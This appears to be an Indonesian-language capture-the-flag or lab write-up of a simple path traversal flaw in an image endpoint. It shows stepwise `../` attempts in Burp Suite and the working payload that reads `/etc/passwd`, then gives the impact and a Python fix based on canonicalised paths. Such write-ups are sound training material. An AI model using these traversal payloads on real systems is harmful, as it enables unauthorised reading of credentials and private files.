# File path traversal, simple case

**Topik:** Path traversal | **Level:** Apprentice | **Tanggal:** 2026-12-29

## Celahnya apa

Path traversal (directory traversal) di fitur tampilan gambar produk. Server menerima nama file dari parameter `filename` lalu langsung menggabungkannya ke path direktori tanpa validasi, sehingga kita bisa naik ke direktori atas menggunakan `../` dan membaca file sistem seperti `/etc/passwd`.

## Petunjuk awal

- Saat membuka halaman produk dan memantau trafik di Burp Suite, gambar dimuat melalui endpoint seperti `GET /image?filename=21.jpg`.
- Parameter `filename` terlihat merujuk langsung ke nama file di filesystem server (bukan ID produk atau hash acak).

## Yang kucoba

| No | Percobaan | Hasil |
|----|-----------|-------|
| 1 | `GET /image?filename=21.jpg` (request asli di Burp Repeater) | `200 OK`, mengembalikan data gambar produk. |
| 2 | `GET /image?filename=../etc/passwd` | `400 Bad Request` — `No such file` (belum cukup naik ke root). |
| 3 | `GET /image?filename=../../etc/passwd` | `400 Bad Request` — `No such file` (masih di bawah root). |
| 4 | `GET /image?filename=../../../etc/passwd` | `200 OK`, isi file `/etc/passwd` tampil di response dan lab selesai. |

## Payload yang berhasil

```http
GET /image?filename=../../../etc/passwd HTTP/1.1
```

## Kenapa berhasil

Server kemungkinan menyusun path file dengan penggabungan string langsung, misalnya:

```text
/var/www/images/ + filename
```

Ketika kita mengirim `../../../etc/passwd`, path yang terbentuk menjadi:

```text
/var/www/images/../../../etc/passwd
```

Sistem operasi menormalkan setiap `../` sebagai "naik satu direktori":
1. `images/` → `/var/www/`
2. `www/` → `/var/`
3. `var/` → `/` (root)

Hasil akhirnya adalah `/etc/passwd`. Karena server tidak memvalidasi, tidak memblokir `../`, dan tidak memastikan hasil path masih berada di dalam `/var/www/images/`, isi `/etc/passwd` langsung dibaca dan dikirim balik sebagai response.

## Dampak di dunia nyata

- **Kebocoran data sensitif:** attacker bisa membaca file konfigurasi aplikasi (`.env`, `config.php`, kredensial database), source code, SSH private key, atau log sistem.
- **Risiko eskalasi:** kredensial atau secret key yang bocor bisa dipakai untuk mengambil alih database, layanan cloud, atau server itu sendiri.
- Pada konfigurasi tertentu yang mengizinkan penulisan file, dampaknya bisa meningkat sampai modifikasi file sistem atau Remote Code Execution (RCE).

## Cara mencegah

1. **Hindari memasukkan input user langsung ke API filesystem** — gunakan ID/token yang dipetakan di server (allowlist) ke nama file yang sah.
2. **Jika tetap harus menerima nama file**, lakukan validasi ketat (allowlist ekstensi/karakter atau ambil `Path(user_input).name`), lalu **canonicalize** path dan pastikan hasil akhirnya tetap berada di dalam direktori dasar:

```python
from pathlib import Path

BASE_DIR = Path("/var/www/images").resolve()


def resolve_image_path(filename: str) -> Path:
    # Tolak karakter path separator / traversal dengan mengambil nama file saja
    if not filename or Path(filename).name != filename:
        raise ValueError("Invalid filename")

    target = (BASE_DIR / filename).resolve()

    # Pastikan hasil canonical path masih di dalam BASE_DIR
    if not target.is_relative_to(BASE_DIR):
        raise ValueError("Access denied")

    if not target.is_file():
        raise FileNotFoundError("File not found")

    return target
```

*(Alternatif yang lebih aman lagi: simpan mapping `{image_id: "21.jpg"}` di database, lalu hanya terima `image_id` dari user.)*

## Pelajaran

- **Hal baru yang kupelajari:** Parameter seperti `filename`, `file`, atau `path` pada endpoint statis (gambar, PDF, export) sangat rawan path traversal jika tidak ada canonicalization dan boundary check (`is_relative_to`).
- **Yang akan kucek lebih dulu lain kali:** Cek semua request yang memuat file di HTTP History Burp Suite, perhatikan ekstensi dan struktur nilainya, lalu uji `../` bertahap (1, 2, 3+ kali) sampai ketemu kedalaman direktori root.
